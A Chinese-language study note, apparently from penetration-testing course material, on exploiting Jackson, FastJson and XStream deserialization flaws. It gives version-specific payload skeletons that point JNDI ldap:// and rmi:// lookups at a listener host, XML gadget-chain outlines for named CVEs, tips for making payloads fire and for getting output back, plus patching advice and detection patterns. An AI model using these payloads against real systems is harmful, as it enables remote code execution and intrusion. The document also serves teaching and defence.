---
tags: [安全, 服务, 待核对]
---

# Jackson、FastJson 与 XStream 反序列化

Jackson 与 FastJson 负责 [JSON](https://developer.mozilla.org/zh-CN/docs/Web/JavaScript/Reference/Global_Objects/JSON)、XStream 负责 XML，三者只做数据格式与对象互转；[反[序列化](https://docs.oracle.com/javase/tutorial/jndi/objects/serial.html)](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)时允许报文指定类名，再借 [JNDI](https://docs.oracle.com/javase/tutorial/jndi/) 或自带 POP 链落到代码执行。

## 只做格式转换，所以没有功能特征

它们没有搜索、上传、登录这类业务入口，判断只能靠数据格式和报错：站点是 Java 应用、报文里出现 JSON 或 XML、这段数据是作为请求参数发出的，三条齐了就把它整体换成 payload 试。Jackson 与 FastJson 都处理 JSON，黑盒里分不出是哪个，两套都试最省事。确认组件也靠报错——发一段格式错误的 JSON，异常页露出 `com.alibaba.fastjson` 或 `jackson` 字样即算确认。白盒直接看 `pom.xml` 依赖版本并全局搜解析入口，见 [[第三方组件依赖挖掘]]；指纹侧的做法见 [[开发框架与组件指纹]]。实战固定两步：抓包替换参数值，请求方式改成 `POST` 由 body 接收。

## Jackson 的 payload 是「类名 + 属性」的二元数组

开启 `enableDefaultTyping` 后，Jackson 遇到数组就取第一个元素当类名、第二个当属性，于是任意类名可写进报文。两个公开洞的差别只在类与字段：

| 编号 | 影响版本 | 触发类 | 字段 |
|---|---|---|---|
| CVE-2020-8840 | 2.0.0 ~ 2.9.10.2 | `org.apache.xbean.propertyeditor.JndiConverter` | `asText` 填 `ldap://<靶机>:1389/x` |
| CVE-2020-35728 | 2.x < 2.9.10.8 | `com.oracle.wls.shaded.org.apache.xalan.lib.sql.JNDIConnectionPool` | `jndiPath` 填 `rmi://<靶机>:1099/x` |

骨架即 `["<触发类全名>", {"<属性名>": "ldap://<靶机>:1389/x"}]`。不知道编号就把两套都试，知道编号只改地址一处。讲义现场查到的两份资料版本口径互相矛盾，教材主张以官方公告为准并实测。

## FastJson 三档版本，payload 与版本强绑定

动作只有「换 payload」，写法却按版本分家：

| 版本 | 要点 |
|---|---|
| ≤ 1.2.24 | `@type` 指向 `com.sun.rowset.JdbcRowSetImpl`，`dataSourceName` 填 `rmi://<靶机>:1099/x`，`autoCommit` 置 `true`；用 JDK 自带类，不依赖项目引包 |
| ≤ 1.2.47 | 先用 `{"@type":"java.lang.Class","val":"...JdbcRowSetImpl"}` 把类塞进缓存，再用第二个 `@type` 引用，绕过黑白名单 |
| ≥ 1.2.80 | 1.2.68 起限制 autoType、1.2.80 再收一轮，只能调项目自身类（`Runtime` 执行字符串变量），或用应用依赖的第三方 jar（groovy、MySQL / PostgreSQL 驱动） |

跨版本对比看依赖前提：1.2.24 与 1.2.47 用 JDK 自带类，项目引没引第三方包都存在；1.2.80 只能用应用自己带的 jar。对照实验因此成立——demo 靠 groovy 加载远程 jar，把 groovy 从 `pom.xml` 注释掉重编译，同一份 payload 立刻失效。换命令也不是改命令串，而是把命令编成新 jar（如 `notepad`）、放到可访问路径、改 payload 里的 jar 地址。

踩坑：拿 1.2.24 的 payload 打 1.2.41 或 1.2.47，现象是「完全没反应、监听端也没请求」，很容易误判成没有漏洞；不知道版本时按 1.2.24 → 1.2.47 → 1.2.80 逐档试。链的机制另见 [[FastJson 反序列化]]。

## XStream 走 XML，类型写在 `class` 属性里

入口特征是接口收 XML，页面常常只写一句 "input your information"，数据格式就是唯一线索。XStream 不认 `@type`，改用标签上的 `class='完整类名'` 与 `serialization='custom'` 指定类型，类在 classpath 里就落到它的 `readObject` 或 setter：

- **CVE-2021-21351**（`<= 1.4.15`）：根标签 `<sorted-set>`，内嵌 `javax.naming.ldap.Rdn_-RdnEntry`，`value` 里挂 `XRTreeFrag` 与 `JdbcRowSetImpl`，仍由 `dataSourceName` 承载 JNDI 地址。
- **CVE-2021-29505**（`<= 1.4.16`）：根标签 `<java.util.PriorityQueue serialization='custom'>`，内层挂 `Packet`，最里层 `sun.rmi.registry.RegistryImpl_Stub` 记录回连 host 与 port，走 JRMP，工具侧用 ysoserial 的 `JRMPListener`。

靶场里同时见到 1.4.10 与 1.4.16，两套都复现成功；公告写 ≤1.4.15 而靶场 1.4.16 也通，这类出入按实测算。

## 有回连没弹窗，先查 JDK 与端口

完全没回连：大概率没这个漏洞，或数据没进解析分支，也可能是代理没关、靶场被挤。收到回连但没弹：一般是 JNDI 受 JDK 版本限制，`trustURLCodebase` 关掉后远程 class 不再加载，见 [[JNDI 注入]]。同一份 payload 反复失败，按序排查：换端口重新生成（1089 不弹换 1099）、换另一种写法、检查粘贴是否多行少行；验证命令是否执行，先用 `ping` 打自己的 DNSLog 域名。

不出网就把结果落到本地：让命令写进站点目录下的静态文件（图片目录存 `.js` 或 `.html`）或返回包字段，再正向去取，见 [[Java 组件漏洞与不出网利用]]、[[不回显带外通信]]。

## 收敛看版本与开关，检测看报文特征

Jackson 升过 `2.9.10.8` 一档，FastJson 升到 `1.2.83` 以上或迁 fastjson2，XStream 升过 `1.4.16`；配置上关 `enableDefaultTyping`、开 `safeMode`、保持 `trustURLCodebase=false`，并禁止业务机主动外连 RMI/LDAP 端口。检测线索：报文里出现 `@type`、以 `["` 开头的类名数组、`<sorted-set>`，或 `jndi:`、`ldap://`、`rmi://` 字面量。

来源：第 83 天讲义；第 83 天视频笔记。相关：[[FastJson 反序列化]]、[[JNDI 注入]]、[[Java 组件漏洞与不出网利用]]、[[第三方组件依赖挖掘]]

[[安全|返回安全]]
